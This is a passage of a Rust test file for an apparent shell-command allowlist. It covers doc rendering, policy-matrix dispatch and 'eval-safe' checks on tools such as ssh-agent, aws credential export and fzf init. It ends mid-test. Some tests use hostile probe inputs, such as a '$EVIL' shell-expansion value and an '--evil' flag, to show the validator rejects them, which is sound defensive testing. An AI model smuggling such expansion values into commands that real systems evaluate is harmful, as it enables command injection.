    // re-research pass.
    let spec = load_one(
        r#"
            [[command]]
            name = "demo"
            researched_version = "9.9.9"
        "#,
    );
    let doc = spec.to_command_doc();
    assert!(!doc.description.contains("9.9.9"), "researched_version leaked into doc body: {}", doc.description,);
}

#[test]
fn require_any_keeps_each_policy_bullet_on_its_own_line() {
    let spec = load_one(
        r#"
            [[command]]
            name = "demo"
            bare = false
            require_any = ["-c", "-d", "-l", "-r"]
            standalone = ["--help", "-c", "-d", "-l", "-r"]
            valued = ["-q"]
        "#,
    );
    let doc = spec.to_command_doc();
    assert_eq!(
        doc.description,
        "\
- Requires -c, -d, -l, -r.
- Allowed standalone flags: --help, -c, -d, -l, -r
- Allowed valued flags: -q"
    );
}

#[test]
fn handler_command_with_doc_body_renders_body() {
    let spec = load_one(
        r#"
            [[command]]
            name = "demo"
            handler = "demo_handler"
            doc_body = "- Allowed standalone flags: --foo\n- Allowed valued flags: --bar"
        "#,
    );
    let doc = spec.to_command_doc();
    assert!(doc.description.contains("--foo"), "body missing --foo: {}", doc.description);
    assert!(doc.description.contains("--bar"), "body missing --bar: {}", doc.description);
}

#[test]
fn handler_command_without_doc_body_renders_empty() {
    let spec = load_one(
        r#"
            [[command]]
            name = "demo"
            handler = "demo_handler"
        "#,
    );
    let doc = spec.to_command_doc();
    assert_eq!(doc.description, "");
}

#[test]
fn handler_command_renders_delegating_subs() {
    // Regression: subs whose kind is DelegateSkip / DelegateAfterSeparator
    // used to render nothing in SubSpec::doc_line, so handler-using
    // commands like magick (delegate_skip = 0 on convert/identify) and
    // php (delegate_skip = 0 on artisan/please) silently dropped
    // those subs from auto-rendered docs. They must surface as
    // delegation lines now.
    let spec = load_one(
        r#"
[[command]]
name = "demo-delegate"
handler = "demo_handler"

[[command.sub]]
name = "passthrough"
delegate_skip = 0

[[command.sub]]
name = "after"
delegate_after = "--"
"#,
    );
    let doc = spec.to_command_doc();
    assert!(doc.description.contains("**passthrough**"), "delegate_skip sub label must render: {}", doc.description,);
    assert!(doc.description.contains("**after**"), "delegate_after sub label must render: {}", doc.description,);
    assert!(doc.description.contains("delegates"), "delegation must be indicated: {}", doc.description,);
}

#[test]
fn matrix_dispatch_routes_parent_action_to_policy() {
    // The [[command.matrix]] primitive expresses "parent ∈ list ×
    // action ∈ map → handler_policy by name." This test exercises:
    // (a) the simple form (action = "policy_name"), (b) the
    // detailed form with a guard, (c) auto-render surfaces it.
    let spec = load_one(
        r#"
[[command]]
name = "demo-matrix"
handler = "demo_handler"

[command.handler_policy.list_policy]
bare = true
standalone = ["--help", "--limit"]

[command.handler_policy.download_policy]
bare = false
standalone = ["--output"]

[[command.matrix]]
parents = ["alpha", "beta"]
level = "Inert"
[command.matrix.actions]
list = "list_policy"

[[command.matrix]]
parents = ["alpha"]
level = "SafeWrite"
[command.matrix.actions.download]
policy = "download_policy"
guard = "--output"
guard_short = "-O"
"#,
    );
    match &spec.kind {
        DispatchKind::Custom { matrices, .. } => {
            assert_eq!(matrices.len(), 2);
            assert_eq!(matrices[0].level, SafetyLevel::Inert);
            assert_eq!(matrices[1].level, SafetyLevel::SafeWrite);
            let list_action = matrices[0].actions.get("list").expect("list action");
            assert_eq!(list_action.policy_key, "list_policy");
            assert!(list_action.guard.is_none());
            let dl = matrices[1].actions.get("download").expect("download action");
            assert_eq!(dl.policy_key, "download_policy");
            assert_eq!(dl.guard.as_deref(), Some("--output"));
            assert_eq!(dl.guard_short.as_deref(), Some("-O"));
        }
        other => panic!("expected Custom, got {other:?}"),
    }

    let doc = spec.to_command_doc();
    assert!(doc.description.contains("Subcommands by action verb"), "matrix section header must render: {}", doc.description,);
    assert!(doc.description.contains("alpha, beta"), "parents must render: {}", doc.description,);
    assert!(doc.description.contains("requires -O/--output"), "guard must render: {}", doc.description,);
}

#[test]
fn matrix_inlines_single_use_policy_summaries() {
    // Reader-friendly: a matrix action whose policy is referenced
    // only by that one entry should inline the flag list right
    // there, not force a scroll to a "shared flag sets" section.
    let spec = load_one(
        r#"
[[command]]
name = "demo-inline"
handler = "demo_handler"

[command.handler_policy.unique]
bare = false
standalone = ["--only-here"]
valued = ["--only-valued"]

[[command.matrix]]
parents = ["alpha"]
level = "Inert"
[command.matrix.actions]
list = "unique"
"#,
    );
    let doc = spec.to_command_doc();
    assert!(doc.description.contains("--only-here"), "single-use policy flags must inline into the matrix entry: {}", doc.description,);
    assert!(
        !doc.description.contains("Shared flag sets"),
        "shared-flag-sets header must NOT render when all policies are single-use: {}",
        doc.description,
    );
}

#[test]
fn sub_with_shared_policy_ref_renders_reference_not_inline() {
    // Regression: a [[command.sub]] using `policy = "key"` where
    // the same key is also referenced 2+ times in the matrix must
    // render the sub as `- **name** — see `key` below`, not
    // inline the flag list. Otherwise the same list appears in
    // both the sub bullet and the **Shared flag sets** section.
    let spec = load_one(
        r#"
[[command]]
name = "demo-shared-sub"
handler = "demo_handler"

[command.handler_policy.canonical]
bare = false
standalone = ["--unique-flag-marker"]
valued = ["--unique-valued-marker"]

[[command.sub]]
name = "alias-sub"
policy = "canonical"
level = "Inert"

[[command.matrix]]
parents = ["alpha", "beta"]
level = "Inert"
[command.matrix.actions]
verify = "canonical"
watch = "canonical"
"#,
    );
    let doc = spec.to_command_doc();
    assert!(
        doc.description.contains("**alias-sub**: see `canonical` below"),
        "sub with shared policy_ref must render as reference: {}",
        doc.description,
    );
    // Unique flag marker appears exactly once — in the shared
    // section. Not in the sub, not duplicated in the matrix.
    let count = doc.description.matches("--unique-flag-marker").count();
    assert_eq!(count, 1, "shared policy flag list must render exactly once (in Shared flag sets): {}", doc.description,);
}

#[test]
fn matrix_references_shared_policies_in_their_own_section() {
    // A policy used 2+ times in the matrix should appear in a
    // **Shared flag sets** section below, with each matrix entry
    // referencing it by name instead of duplicating the flag list.
    let spec = load_one(
        r#"
[[command]]
name = "demo-shared"
handler = "demo_handler"

[command.handler_policy.shared]
bare = false
standalone = ["--web", "-w"]
valued = ["--repo"]

[[command.matrix]]
parents = ["alpha", "beta"]
level = "Inert"
[command.matrix.actions]
verify = "shared"
watch = "shared"
"#,
    );
    let doc = spec.to_command_doc();
    assert!(doc.description.contains("Shared flag sets"), "shared section must render when a policy is used 2+ times: {}", doc.description,);
    assert!(doc.description.contains("see `shared` below"), "matrix entry must reference the shared policy by name: {}", doc.description,);
    // Flag list should appear in shared section, not twice inline.
    let occurrences = doc.description.matches("--web").count();
    assert_eq!(
        occurrences, 1,
        "shared policy flags should appear once (in the shared section), not be duplicated across matrix entries: {}",
        doc.description,
    );
}

#[test]
fn check_handler_policy_returns_false_for_missing_key() {
    // Built spec without the requested policy key — handler should
    // get back `false` (i.e. denial) rather than a panic.
    let spec = load_one(
        r#"
[[command]]
name = "demo-cp"
handler = "demo_handler"

[command.handler_policy.list]
bare = true
standalone = ["--help"]
"#,
    );
    match &spec.kind {
        DispatchKind::Custom { handler_policies, .. } => {
            assert!(handler_policies.contains_key("list"));
            assert!(!handler_policies.contains_key("nope"));
        }
        other => panic!("expected Custom, got {other:?}"),
    }
}

#[test]
fn handler_command_with_only_a_fallback_renders_no_subcommand_header() {
    let spec = load_one(
        r#"
[[command]]
name = "demo-flat"
handler = "demo_handler"

[command.fallback]
level = "Inert"
bare = false
standalone = ["--help", "--version"]
"#,
    );
    let doc = spec.to_command_doc();
    assert!(!doc.description.contains("Without a subcommand"), "a command with no subcommands needs no header: {}", doc.description);
    assert!(doc.description.contains("- Allowed standalone flags: --help, --version"), "fallback flags must render: {}", doc.description);
}

#[test]
fn handler_command_renders_subs_and_fallback_data() {
    // Auto-render: a handler-using command's [[command.sub]] and
    // [command.fallback] data must surface in the doc description
    // alongside any handwritten doc_body, so docs stay in sync with
    // the TOML allowlist instead of relying on hand-edited prose.
    let spec = load_one(
        r#"
[[command]]
name = "demo-render"
handler = "demo_handler"
doc_body = "Routing prose explaining the dispatch."

[[command.sub]]
name = "diag"
standalone = ["--help", "-h"]
max_positional = 0

[[command.sub]]
name = "list"
level = "SafeRead"
standalone = ["--help"]

[command.fallback]
level = "Inert"
bare = true
max_positional = 1
positional_shape = "path"
standalone = ["--help"]
valued = ["--type"]
"#,
    );
    let doc = spec.to_command_doc();
    assert!(doc.description.contains("Routing prose explaining"), "doc_body must still render: {}", doc.description,);
    assert!(doc.description.contains("**diag**"), "TOML-declared sub `diag` must render: {}", doc.description,);
    assert!(doc.description.contains("**list**"), "TOML-declared sub `list` must render: {}", doc.description,);
    assert!(doc.description.contains("Without a subcommand"), "bare-flag section header must render: {}", doc.description,);
    assert!(doc.description.contains("--type"), "fallback valued flags must render: {}", doc.description,);
    assert!(doc.description.contains("must look like a path"), "positional_shape must render: {}", doc.description,);
}

#[test]
fn handler_sub_with_doc_body_renders_in_parent_body() {
    let spec = load_one(
        r#"
            [[command]]
            name = "demo"
            bare = false
            [[command.sub]]
            name = "rare-mode"
            handler = "demo_sub"
            doc_body = "requires --opt with one of red, green, blue"
        "#,
    );
    let doc = spec.to_command_doc();
    assert!(doc.description.contains("**rare-mode**"), "body missing sub label: {}", doc.description,);
    assert!(doc.description.contains("requires --opt"), "body missing sub doc_body: {}", doc.description,);
}

#[test]
fn handler_sub_without_doc_body_renders_label_only() {
    let spec = load_one(
        r#"
            [[command]]
            name = "demo"
            bare = false
            [[command.sub]]
            name = "rare-mode"
            handler = "demo_sub"
        "#,
    );
    let doc = spec.to_command_doc();
    assert!(doc.description.contains("**rare-mode**"), "body missing sub label: {}", doc.description,);
}

#[test]
fn doc_body_does_not_affect_dispatch_for_handler_command() {
    // Sanity-check: doc_body is purely a docs concern; the handler
    // is still what gets dispatched. We use a known handler (php)
    // because tests can't register new handlers at runtime.
    let spec = load_one(
        r#"
            [[command]]
            name = "php"
            handler = "php"
            doc_body = "anything here"
        "#,
    );
    // bare php still denied via the handler
    assert_eq!(super::dispatch_spec(&toks(&["php"]), &spec), Verdict::Denied,);
}

// eval_safe build-time validation

#[test]
fn eval_safe_flags_without_tag_is_rejected_at_command_level() {
    assert_rejected(
        r#"
            [[command]]
            name = "ssh-agent"
            bare = true
            eval_safe_flags = ["-s"]
        "#,
        "eval_safe_flags` without `eval_safe = true",
    );
}

#[test]
fn eval_safe_flags_without_tag_is_rejected_on_a_sub() {
    assert_rejected(
        r#"
            [[command]]
            name = "demo"
            [[command.sub]]
            name = "init"
            eval_safe_flags = ["--shims"]
        "#,
        "eval_safe_flags` without `eval_safe = true",
    );
}

#[test]
fn eval_safe_command_with_subs_is_rejected() {
    assert_rejected(
        r#"
            [[command]]
            name = "demo"
            researched_version = "test"
            eval_safe = true
            [[command.sub]]
            name = "init"
        "#,
        "eval_safe = true` at the command level AND",
    );
}

/// Command-level `eval_safe = true` IS allowed alongside
/// `handler = "..."`. The walker reads spec.eval_safe directly at
/// the leaf; no handler introspection is needed. The contributor
/// takes responsibility for vouching that every invocation the
/// handler accepts AND that passes the eval_safe_* flag checks
/// produces shell-init stdout. Sub-level handler+eval_safe is
/// still rejected because it'd require descending the handler's
/// own dispatch tree.
#[test]
fn eval_safe_handler_command_builds() {
    let spec = load_one(
        r#"
            [[command]]
            name = "php"
            researched_version = "test"
            handler = "php"
            eval_safe = true
            eval_safe_flags = ["--bash"]
            eval_safe_required_flags = ["--bash"]
        "#,
    );
    assert!(spec.eval_safe);
    assert!(super::is_eval_safe_for_spec(&spec, &toks(&["php", "--bash"])));
    // Required flag missing => denied.
    assert!(!super::is_eval_safe_for_spec(&spec, &toks(&["php"])));
}

#[test]
fn eval_safe_wrapper_command_is_rejected() {
    assert_rejected(
        r#"
            [[command]]
            name = "demo"
            researched_version = "test"
            eval_safe = true
            [command.wrapper]
            positional_skip = 1
        "#,
        "eval_safe = true` AND `[command.wrapper]",
    );
}

#[test]
fn eval_safe_with_deny_is_rejected() {
    assert_rejected(
        r#"
            [[command]]
            name = "demo"
            researched_version = "test"
            deny = true
            eval_safe = true
        "#,
        "deny = true` and `eval_safe = true",
    );
}

#[test]
fn eval_safe_sub_with_nested_subs_is_rejected() {
    assert_rejected(
        r#"
            [[command]]
            name = "demo"
            researched_version = "test"
            [[command.sub]]
            name = "config"
            eval_safe = true
            [[command.sub.sub]]
            name = "get"
        "#,
        "eval_safe = true` AND has nested",
    );
}

#[test]
fn eval_safe_handler_sub_is_rejected() {
    assert_rejected(
        r#"
            [[command]]
            name = "demo"
            researched_version = "test"
            [[command.sub]]
            name = "init"
            handler = "php"
            eval_safe = true
        "#,
        "eval_safe = true` AND `handler",
    );
}

#[test]
fn eval_safe_delegate_sub_is_rejected() {
    assert_rejected(
        r#"
            [[command]]
            name = "demo"
            researched_version = "test"
            [[command.sub]]
            name = "exec"
            delegate_after = "--"
            eval_safe = true
        "#,
        "eval_safe = true` AND delegates",
    );
}

#[test]
fn eval_safe_on_flat_command_builds() {
    let spec = load_one(
        r#"
            [[command]]
            name = "ssh-agent"
            bare = true
            eval_safe = true
            researched_version = "OpenSSH 9.8"
        "#,
    );
    assert!(spec.eval_safe);
    assert!(spec.eval_safe_flags.is_empty());
}

#[test]
fn eval_safe_command_without_researched_version_is_rejected() {
    assert_rejected(
        r#"
            [[command]]
            name = "ssh-agent"
            bare = true
            eval_safe = true
        "#,
        "but no `researched_version",
    );
}

#[test]
fn eval_safe_sub_without_command_researched_version_is_rejected() {
    assert_rejected(
        r#"
            [[command]]
            name = "demo"
            [[command.sub]]
            name = "init"
            bare = false
            max_positional = 1
            eval_safe = true
        "#,
        "but no `researched_version",
    );
}

#[test]
fn eval_safe_sub_with_command_researched_version_builds() {
    let spec = load_one(
        r#"
            [[command]]
            name = "demo"
            researched_version = "v1.0"
            [[command.sub]]
            name = "init"
            bare = false
            max_positional = 1
            eval_safe = true
        "#,
    );
    let DispatchKind::Branching { subs, .. } = &spec.kind else {
        panic!("expected branching kind");
    };
    let init = subs.iter().find(|s| s.name == "init").expect("init sub");
    assert!(init.eval_safe);
}

#[test]
fn eval_safe_on_leaf_sub_builds() {
    let spec = load_one(
        r#"
            [[command]]
            name = "demo"
            researched_version = "v1.0"
            [[command.sub]]
            name = "init"
            bare = false
            max_positional = 1
            standalone = ["--shims"]
            eval_safe = true
            eval_safe_flags = ["--shims"]
        "#,
    );
    // The walker tests live in src/tests.rs and exercise the full
    // path; here we only confirm the build succeeds for a tagged
    // leaf sub.
    let DispatchKind::Branching { subs, .. } = &spec.kind else {
        panic!("expected branching kind, got {:?}", spec.kind);
    };
    let init = subs.iter().find(|s| s.name == "init").expect("init sub");
    assert!(init.eval_safe);
    assert_eq!(init.eval_safe_flags, vec!["--shims".to_string()]);
}

// Walker descent — Branching and Custom kinds

/// A tagged leaf sub inside a handler-based (Custom kind) command is
/// reached by the walker. Before Gap A this descent silently failed
/// because the walker only matched `Branching`.
#[test]
fn walker_descends_custom_subs() {
    let spec = load_one(
        r#"
            [[command]]
            name = "php"
            handler = "php"
            researched_version = "v1.0"
            [[command.sub]]
            name = "demo-init"
            bare = true
            max_positional = 0
            eval_safe = true
        "#,
    );
    assert!(matches!(spec.kind, DispatchKind::Custom { .. }));
    assert!(super::is_eval_safe_for_spec(&spec, &toks(&["php", "demo-init"])));
}

/// Untagged subs inside a Custom kind do NOT inherit the parent's
/// status. The walker descends to the leaf and finds it untagged.
#[test]
fn walker_custom_untagged_sub_denied() {
    let spec = load_one(
        r#"
            [[command]]
            name = "php"
            handler = "php"
            researched_version = "v1.0"
            [[command.sub]]
            name = "demo-init"
            bare = true
            max_positional = 0
        "#,
    );
    assert!(!super::is_eval_safe_for_spec(&spec, &toks(&["php", "demo-init"])));
}

/// Walker descent through Custom must behave identically to Branching
/// when the sub structure is the same. This isolates the descent
/// change from any unintended behavior shift.
#[test]
fn walker_branching_and_custom_descent_agree() {
    let branching = load_one(
        r#"
            [[command]]
            name = "demo"
            researched_version = "v1.0"
            [[command.sub]]
            name = "init"
            bare = true
            max_positional = 0
            eval_safe = true
        "#,
    );
    let custom = load_one(
        r#"
            [[command]]
            name = "demo"
            handler = "php"
            researched_version = "v1.0"
            [[command.sub]]
            name = "init"
            bare = true
            max_positional = 0
            eval_safe = true
        "#,
    );
    for tail in [vec!["init"], vec!["init", "x"], vec!["other"], vec![]] {
        let mut tokens = vec!["demo"];
        tokens.extend(tail.iter().copied());
        let parsed = toks(&tokens);
        assert_eq!(
            super::is_eval_safe_for_spec(&branching, &parsed),
            super::is_eval_safe_for_spec(&custom, &parsed),
            "descent disagrees for tail {tail:?}",
        );
    }
}

/// Empty token list never returns true (defense in depth — caller
/// shouldn't pass empties but we guarantee the answer regardless).
#[test]
fn walker_empty_tokens_returns_false() {
    let spec = load_one(
        r#"
            [[command]]
            name = "demo"
            researched_version = "v1.0"
            bare = true
            eval_safe = true
        "#,
    );
    assert!(!super::is_eval_safe_for_spec(&spec, &[]));
}

proptest::proptest! {
    /// For any spec built from a tagged sub-only TOML, the walker
    /// returns true iff the tokens exactly traverse to the tagged
    /// sub and the tail satisfies the flag allowlist. We model the
    /// tail as a single shell-name positional plus a subset of the
    /// allowed flags — both should always be eval-safe.
    #[test]
    fn walker_accepts_traversal_to_tagged_leaf(
        shell in proptest::string::string_regex("[a-z]{1,8}").expect("regex"),
        extra_flags in proptest::collection::vec(proptest::sample::select(vec!["--alpha", "--beta", "--gamma"]), 0..4),
    ) {
        let spec = load_one(r#"
                [[command]]
                name = "demo"
                researched_version = "v1.0"
                [[command.sub]]
                name = "init"
                bare = false
                max_positional = 1
                standalone = ["--alpha", "--beta", "--gamma"]
                eval_safe = true
                eval_safe_flags = ["--alpha", "--beta", "--gamma"]
            "#);
        let mut words = vec!["demo".to_string(), "init".to_string(), shell.clone()];
        for f in &extra_flags { words.push((*f).to_string()); }
        let tokens: Vec<Token> = words.iter().map(|s| Token::from_test(s.as_str())).collect();
        proptest::prop_assert!(
            super::is_eval_safe_for_spec(&spec, &tokens),
            "walker rejected legal traversal: {words:?}"
        );
    }

    /// For any spec whose tagged sub's eval_safe_flags is empty, ANY
    /// flag in the substituted tail is denied. This is the
    /// allowlist-only invariant: presence-of-tag alone never opens
    /// the flag surface.
    #[test]
    fn walker_rejects_any_flag_when_allowlist_empty(
        flag in proptest::sample::select(vec!["--anything", "--help", "-v", "-h", "--evil"]),
    ) {
        let spec = load_one(r#"
                [[command]]
                name = "demo"
                researched_version = "v1.0"
                [[command.sub]]
                name = "init"
                bare = true
                max_positional = 0
                eval_safe = true
            "#);
        let tokens = toks(&["demo", "init", flag]);
        proptest::prop_assert!(
            !super::is_eval_safe_for_spec(&spec, &tokens),
            "walker accepted flag despite empty allowlist: {flag}"
        );
    }
}

// Per-flag value allowlist (Gap C)

fn aws_export_credentials_spec() -> CommandSpec {
    load_one(
        r#"
            [[command]]
            name = "demo"
            researched_version = "v1.0"
            [[command.sub]]
            name = "export"
            bare = true
            max_positional = 0
            standalone = ["--help"]
            valued = ["--format", "--profile"]
            eval_safe = true
            eval_safe_flags = ["--format", "--profile"]
            [command.sub.eval_safe_flag_values]
            --format = ["env", "env-no-export", "fish", "powershell", "windows-cmd"]
            --profile = []
        "#,
    )
}

#[test]
fn flag_value_allowlist_accepts_listed_value_space_form() {
    let spec = aws_export_credentials_spec();
    assert!(super::is_eval_safe_for_spec(&spec, &toks(&["demo", "export", "--format", "env"])));
}

#[test]
fn flag_value_allowlist_accepts_listed_value_eq_form() {
    let spec = aws_export_credentials_spec();
    assert!(super::is_eval_safe_for_spec(&spec, &toks(&["demo", "export", "--format=env"])));
}

#[test]
fn flag_value_allowlist_rejects_unlisted_value() {
    let spec = aws_export_credentials_spec();
    assert!(!super::is_eval_safe_for_spec(&spec, &toks(&["demo", "export", "--format", "json"])));
    assert!(!super::is_eval_safe_for_spec(&spec, &toks(&["demo", "export", "--format=json"])));
    assert!(!super::is_eval_safe_for_spec(&spec, &toks(&["demo", "export", "--format=process"])));
}

#[test]
fn flag_value_allowlist_rejects_missing_value() {
    let spec = aws_export_credentials_spec();
    // --format with no following token is denied — the flag is
    // structurally valued in eval_safe_flag_values.
    assert!(!super::is_eval_safe_for_spec(&spec, &toks(&["demo", "export", "--format"])));
}

#[test]
fn flag_value_allowlist_rejects_empty_value() {
    let spec = aws_export_credentials_spec();
    // Empty value via either form is denied for any valued flag
    // declared in eval_safe_flag_values — including the
    // explicit-unrestricted `--profile = []` posture. The bare-
    // literal alphabet check vacuously passes empty strings, so
    // the walker has to reject explicitly.
    assert!(!super::is_eval_safe_for_spec(&spec, &toks(&["demo", "export", "--format="])));
    assert!(!super::is_eval_safe_for_spec(&spec, &toks(&["demo", "export", "--format", ""])));
    assert!(!super::is_eval_safe_for_spec(&spec, &toks(&["demo", "export", "--profile="])));
    assert!(!super::is_eval_safe_for_spec(&spec, &toks(&["demo", "export", "--profile", ""])));
}

#[test]
fn flag_value_allowlist_does_not_affect_other_flags() {
    let spec = aws_export_credentials_spec();
    // --profile is allowed without value-checking (not in
    // eval_safe_flag_values); any value reaching the walker is OK
    // because the bare-literal alphabet was checked upstream.
    assert!(super::is_eval_safe_for_spec(&spec, &toks(&["demo", "export", "--profile", "dev"])));
    assert!(super::is_eval_safe_for_spec(&spec, &toks(&["demo", "export", "--profile=dev"])));
}

#[test]
fn flag_value_allowlist_combines_with_other_flags() {
    let spec = aws_export_credentials_spec();
    assert!(super::is_eval_safe_for_spec(&spec, &toks(&["demo", "export", "--format", "env", "--profile", "dev"]),));
    // Bad value still denies, even with other valid flags present.
    assert!(!super::is_eval_safe_for_spec(&spec, &toks(&["demo", "export", "--profile", "dev", "--format", "json"]),));
}

#[test]
fn flag_value_without_flag_in_allowlist_is_rejected() {
    assert_rejected(
        r#"
            [[command]]
            name = "demo"
            researched_version = "v1.0"
            [[command.sub]]
            name = "export"
            bare = true
            max_positional = 0
            valued = ["--format"]
            eval_safe = true
            eval_safe_flags = ["--profile"]
            [command.sub.eval_safe_flag_values]
            --format = ["env"]
        "#,
        "eval_safe_flag_values` but not in `eval_safe_flags",
    );
}

#[test]
fn flag_value_with_expansion_trigger_is_rejected() {
    assert_rejected(
        r#"
            [[command]]
            name = "demo"
            researched_version = "v1.0"
            [[command.sub]]
            name = "export"
            bare = true
            max_positional = 0
            standalone = ["--format"]
            eval_safe = true
            eval_safe_flags = ["--format"]
            [command.sub.eval_safe_flag_values]
            --format = ["$EVIL"]
        "#,
        "characters outside `[a-zA-Z0-9_./=-]",
    );
}

proptest::proptest! {
    /// For any spec with `eval_safe_flag_values = {"--format": [<set>]}`,
    /// only values in the set are accepted, regardless of form
    /// (space-separated or `=`-joined). Generated test values are
    /// constrained to the bare-literal alphabet to bypass the
    /// upstream alphabet check.
    #[test]
    fn walker_value_allowlist_is_exhaustive(
        value in proptest::string::string_regex("[a-z]{1,8}").expect("regex"),
        form in proptest::sample::select(vec!["space", "eq"]),
    ) {
        let allowed_values = ["env", "json", "fish", "windows-cmd"];
        let spec = load_one(r#"
                [[command]]
                name = "demo"
                researched_version = "v1.0"
                [[command.sub]]
                name = "export"
                bare = true
                max_positional = 0
                standalone = ["--format"]
                eval_safe = true
                eval_safe_flags = ["--format"]
                [command.sub.eval_safe_flag_values]
                --format = ["env", "json", "fish", "windows-cmd"]
            "#);
        let tokens = match form {
            "eq" => toks(&["demo", "export", &format!("--format={value}")]),
            _ => toks(&["demo", "export", "--format", &value]),
        };
        let expected = allowed_values.contains(&value.as_str());
        let actual = super::is_eval_safe_for_spec(&spec, &tokens);
        proptest::prop_assert_eq!(
            actual,
            expected,
            "walker disagreed for value {:?} (form={}): expected {}, got {}",
            value, form, expected, actual,
        );
    }
}

// Required-flag-from-set (Gap B)

fn fzf_shell_init_spec() -> CommandSpec {
    load_one(
        r#"
            [[command]]
            name = "demo"
            researched_version = "v1.0"
            bare = false
            max_positional = 0
            standalone = ["--bash", "--zsh", "--fish", "--nushell"]
            eval_safe = true
            eval_safe_flags = ["--bash", "--zsh", "--fish", "--nushell"]
            eval_safe_required_flags = ["--bash", "--zsh", "--fish", "--nushell"]
        "#,
    )
}

#[test]
fn required_flags_bare_invocation_denied() {
    let spec = fzf_shell_init_spec();
    assert!(!super::is_eval_safe_for_spec(&spec, &toks(&["demo"])));
}

#[test]
fn required_flags_one_present_allowed() {
    let spec = fzf_shell_init_spec();
    for flag in ["--bash", "--zsh", "--fish", "--nushell"] {
        assert!(super::is_eval_safe_for_spec(&spec, &toks(&["demo", flag])), "{flag} should satisfy required-flag check",);
    }
}

#[test]
fn required_flags_two_present_allowed() {
    let spec = fzf_shell_init_spec();
    assert!(super::is_eval_safe_for_spec(&spec, &toks(&["demo", "--bash", "--zsh"])));
}

#[test]
fn required_flags_unrelated_allowed_flag_denied() {
    // Allowlist a "harmless" flag alongside the required set, but
    // require one of the init flags. An invocation with only the
    // harmless flag should still be denied.
    let spec = load_one(
        r#"
            [[command]]
            name = "demo"
            researched_version = "v1.0"
            bare = false
            max_positional = 0
            standalone = ["--bash", "--zsh", "--verbose"]
            eval_safe = true
            eval_safe_flags = ["--bash", "--zsh", "--verbose"]
            eval_safe_required_flags = ["--bash", "--zsh"]
        "#,
    );
    assert!(super::is_eval_safe_for_spec(&spec, &toks(&["demo", "--bash"])));
    assert!(super::is_eval_safe_for_spec(&spec, &toks(&["demo", "--bash", "--verbose"])));
    // --verbose alone misses the required set.
    assert!(!super::is_eval_safe_for_spec(&spec, &toks(&["demo", "--verbose"])));
}

#[test]
fn required_flags_empty_does_not_constrain() {
    // Default behavior (mise activate shape): empty required_flags
    // means bare invocation is fine.
    let spec = load_one(
        r#"
            [[command]]
            name = "demo"
            researched_version = "v1.0"
            [[command.sub]]
            name = "activate"
            bare = true
            max_positional = 0
            eval_safe = true
        "#,
    );
    assert!(super::is_eval_safe_for_spec(&spec, &toks(&["demo", "activate"])));
}

#[test]
fn required_flag_not_in_allowlist_is_rejected() {
    assert_rejected(
        r#"
            [[command]]
            name = "demo"
            researched_version = "v1.0"
            bare = false
            max_positional = 0
            standalone = ["--bash"]
            eval_safe = true
            eval_safe_flags = ["--bash"]
            eval_safe_required_flags = ["--bash", "--zsh"]
        "#,
        "eval_safe_required_flags` but not in `eval_safe_flags",
    );
}

proptest::proptest! {
    /// For any spec with `eval_safe_required_flags = [...]`, the
    /// walker accepts iff at least one of those flags is present
    /// in the invocation (and every flag is in the allowlist).
    /// We model the invocation as a random subset of the allowed
    /// flags.
    #[test]
    fn walker_required_flag_invariant(
        include_bash in proptest::bool::ANY,
        include_zsh in proptest::bool::ANY,
        include_fish in proptest::bool::ANY,
        include_nushell in proptest::bool::ANY,
    ) {
        let spec = fzf_shell_init_spec();
        let mut words = vec!["demo"];
        if include_bash { words.push("--bash"); }
        if include_zsh { words.push("--zsh"); }
        if include_fish { words.push("--fish"); }
        if include_nushell { words.push("--nushell"); }
        let any_present = include_bash || include_zsh || include_fish || include_nushell;
        let tokens = toks(&words);
        let actual = super::is_eval_safe_for_spec(&spec, &tokens);
        proptest::prop_assert_eq!(
            actual,
            any_present,
            "walker disagreed for {:?}: expected {}, got {}",
            words, any_present, actual,
        );
    }
}

// Adversarial-review hardening (must-fix #1, H3, H4)

/// Must-fix #1: a valued flag tagged eval-safe without an entry in
/// `eval_safe_flag_values` panics at build time. This catches the
/// aws v0.196.0 near-miss pattern where `--format` defaulting to
/// `process` (JSON) would substitute JSON into eval.
#[test]
fn valued_flag_without_value_posture_is_rejected_on_a_sub() {
    assert_rejected(
        r#"
            [[command]]
            name = "demo"
            researched_version = "v1.0"
            [[command.sub]]
            name = "export"
            bare = true
            max_positional = 0
            valued = ["--format"]
            eval_safe = true
            eval_safe_flags = ["--format"]
        "#,
        "Every valued flag tagged eval-safe must declare its value posture",
    );
}

/// Same check applied at command level for flat commands.
#[test]
fn valued_flag_without_value_posture_is_rejected_at_command_level() {
    assert_rejected(
        r#"
            [[command]]
            name = "demo"
            researched_version = "v1.0"
            bare = true
            valued = ["--format"]
            eval_safe = true
            eval_safe_flags = ["--format"]
        "#,
        "Every valued flag tagged eval-safe must declare its value posture",
    );
}

/// Explicit-unrestricted form (`= []`) is the documented opt-out
/// for valued flags whose value doesn't affect stdout shape (like
/// `--profile NAME`). The build must accept this — it's the
/// contributor declaring "I considered this and decided no value
/// allowlist is needed."
#[test]
fn valued_flag_explicit_unrestricted_builds() {
    let spec = load_one(
        r#"
            [[command]]
            name = "demo"
            researched_version = "v1.0"
            [[command.sub]]
            name = "export"
            bare = true
            max_positional = 0
            valued = ["--profile"]
            eval_safe = true
            eval_safe_flags = ["--profile"]
            [command.sub.eval_safe_flag_values]
            --profile = []
        "#,
    );
    // Walker accepts any bare-literal value for the unrestricted flag.
    assert!(super::is_eval_safe_for_spec(&spec, &toks(&["demo", "export", "--profile", "dev"])));
    assert!(super::is_eval_safe_for_spec(&spec, &toks(&["demo", "export", "--profile=staging"])));
    // But the flag is still structurally valued: missing value denies.
    assert!(!super::is_eval_safe_for_spec(&spec, &toks(&["demo", "export", "--profile"])));
}

/// H3: combined short-flag clusters (`-sk`) are intentionally
/// denied even when the individual flags are tagged. The walker
/// compares the whole token `-sk` against `eval_safe_flags`; it
/// never matches the entries `-s` and `-k` separately. This
/// matters because cluster parsing has subtle order-dependent
/// semantics across tools and the eval-safe contract should be
/// "the exact flag-token the contributor vetted, not a cluster."
#[test]
fn walker_denies_combined_short_cluster() {
    let spec = load_one(
        r#"
            [[command]]
            name = "demo"
            researched_version = "v1.0"
            bare = true
            standalone = ["-s", "-k", "-sk"]
            eval_safe = true
            eval_safe_flags = ["-s", "-k"]
        "#,
    );
    assert!(super::is_eval_safe_for_spec(&spec, &toks(&["demo", "-s"])));
    assert!(super::is_eval_safe_for_spec(&spec, &toks(&["demo", "-k"])));
    assert!(super::is_eval_safe_for_spec(&spec, &toks(&["demo", "-s", "-k"])));
    // Clustering: walker compares "-sk" against eval_safe_flags
